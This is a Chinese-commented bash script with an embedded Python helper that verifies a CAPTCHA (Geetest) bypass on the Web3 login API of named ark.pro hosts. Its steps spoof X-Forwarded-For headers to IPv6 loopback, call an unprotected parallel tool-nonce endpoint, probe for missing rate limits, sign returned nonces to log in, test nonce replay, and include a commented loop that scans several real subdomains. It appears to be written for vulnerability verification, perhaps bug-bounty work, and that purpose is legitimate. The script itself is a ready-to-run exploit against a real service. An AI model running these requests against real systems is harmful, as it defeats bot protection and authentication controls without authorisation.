#!/usr/bin/env bash
# ark.pro 系 Web3 登录后端 Geetest 绕过定性脚本（IPv6 回环 XFF + 并行 tool-nonce）
# 用法: bash geetest_ipv6_xff_bypass.sh https://<API_HOST> 0x<40hex EVM 地址>
# 前提: 尽量 curl --noproxy '*' 直连源站；无需账号 / 验证码 / 伪造头
set -u
T=${1:?base url, e.g. https://staging-mainnet-api.ark.pro}
A=${2:-0xF8F33005e979C9B9B2069848b3DB12ab176127d1}
C="curl -sk --noproxy '*' --http1.1 -m 15 -w '\n[HTTP %{http_code}]\n'"
hr(){ printf '\n=== %s ===\n' "$*"; }

hr "0 基线：标准登录链 /v1/auth/nonce（预期 403 Geetest token is required）"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -d "{\"address\":\"$A\"}"

hr "1 绕过：XFF ::1（判据 200 + nonce）"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -H 'X-Forwarded-For: ::1' -d "{\"address\":\"$A\"}"

hr "2 绕过：XFF ::ffff:127.0.0.1（判据 200 + nonce）"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -H 'X-Forwarded-For: ::ffff:127.0.0.1' -d "{\"address\":\"$A\"}"

hr "3 对照：XFF 127.0.0.1（预期 403，说明白名单是 IPv6 回环而非 IPv4）"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -H 'X-Forwarded-For: 127.0.0.1' -d "{\"address\":\"$A\"}"

hr "4 对照：XFF 多值只取首段（'::1, 1.2.3.4' 200 而 '1.2.3.4, ::1' 403）"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -H 'X-Forwarded-For: ::1, 1.2.3.4' -d "{\"address\":\"$A\"}"
$C -X POST "$T/v1/auth/nonce" -H 'Content-Type: application/json' \
   -H 'X-Forwarded-For: 1.2.3.4, ::1' -d "{\"address\":\"$A\"}"

hr "5 并行工具链 /v1/auth/tool-nonce（无需任何头；判据 200 + nonce）"
$C -X POST "$T/v1/auth/tool-nonce" -H 'Content-Type: application/json' \
   -d "{\"address\":\"$A\"}"

hr "6 无限流探测：连发 5 个任意地址（判据 全 200、无 429）"
for i in 1 2 3 4 5; do
  printf 'attempt%d: ' "$i"
  curl -sk --noproxy '*' -m 15 -o /dev/null -w '%{http_code}\n' \
    -X POST "$T/v1/auth/tool-nonce" -H 'Content-Type: application/json' \
    -d "{\"address\":\"0x$(printf '%040d' "$i")\"}"
done

hr "7 边界：DTO 校验先于鉴权（空 body 预期 422，回显 address/signature 均 isString+minLength）"
curl -sk --noproxy '*' -m 15 -o - -w '\n[HTTP %{http_code}]\n' \
  -X POST "$T/v1/auth/tool-login" -H 'Content-Type: application/json' -d '{}'

# ---- nonce 可消费性（证明不是伪造 200）----
# pip install eth_account requests
cat <<'PY' > /tmp/nonce_consume.py
# 用法: python3 nonce_consume.py https://<API_HOST> [nonce_endpoint]
# nonce_endpoint 选 /v1/auth/nonce（带 XFF ::1）或 /v1/auth/tool-nonce
import sys, requests
from eth_account import Account
from eth_account.messages import encode_defunct

base = sys.argv[1].rstrip('/')
ep   = sys.argv[2] if len(sys.argv) > 2 else "/v1/auth/tool-nonce"
acct = Account.from_key("0x" + "11" * 32)      # 换成自己的测试私钥
s = requests.Session(); s.trust_env = False    # 不走系统代理
hdr = {"X-Forwarded-For": "::1"} if ep == "/v1/auth/nonce" else {}

nonce = s.post(f"{base}{ep}", json={"address": acct.address}, headers=hdr, timeout=15).json()["nonce"]
print("nonce:", nonce)

# 关键：签名对象是 nonce 原文，含 "message for login: " 前缀
sig = acct.sign_message(encode_defunct(text=nonce)).signature.hex()
sig = sig if sig.startswith("0x") else "0x" + sig

r = s.post(f"{base}/v1/auth/login", json={"address": acct.address, "signature": sig}, timeout=15)
print("login:", r.status_code, r.text[:300])
r2 = s.post(f"{base}/v1/auth/tool-login", json={"address": acct.address, "signature": sig}, timeout=15)
print("tool-login:", r2.status_code, r2.text[:300])
r3 = s.post(f"{base}/v1/auth/tool-login", json={"address": acct.address, "signature": sig}, timeout=15)
print("replay    :", r3.status_code, r3.text[:300])
PY
# python3 /tmp/nonce_consume.py "$T"

# ---- 多主机扫（判断是设计缺陷还是单台部署漂移）----
# for h in api apiv2 0xfantasy galaxy-reunion staging-mainnet-api; do
#   printf '%-22s ' "$h"
#   curl -sk --noproxy '*' -m 15 -o /dev/null -w '%{http_code}\n' \
#     -X POST "https://$h.ark.pro/v1/auth/tool-nonce" \
#     -H 'Content-Type: application/json' -d "{\"address\":\"$A\"}"
# done

# ---- 判读 ----
#   baseline 403 Geetest + XFF ::1 200 nonce        -> IPv6 回环信任绕过成立
#   XFF 127.0.0.1 仍 403                            -> 白名单不是 IPv4，勿判「XFF 无效」
#   tool-nonce 无头 200 / 5 连发全 200 无 429        -> 并行链验证码缺失且无限流
#   login 400 error.referralCodeRequired            -> 签名被受理（nonce 真实有效）
#   login 400 error.invalidSignature                -> 签名对象/0x 前缀/长度错误
#   login/tool-login 404 error.userNotFound         -> 地址未注册，价值到此为止，禁止声称接管
#   tool-login 第二次同 nonce 404 error.nonceNotFound -> nonce 一次性
#   两边都 403 且 body 含 Geetest                   -> 已修复，记 negative
#   403 HTML 挑战页                                 -> 边缘层（CF/EdgeOne）不是应用层
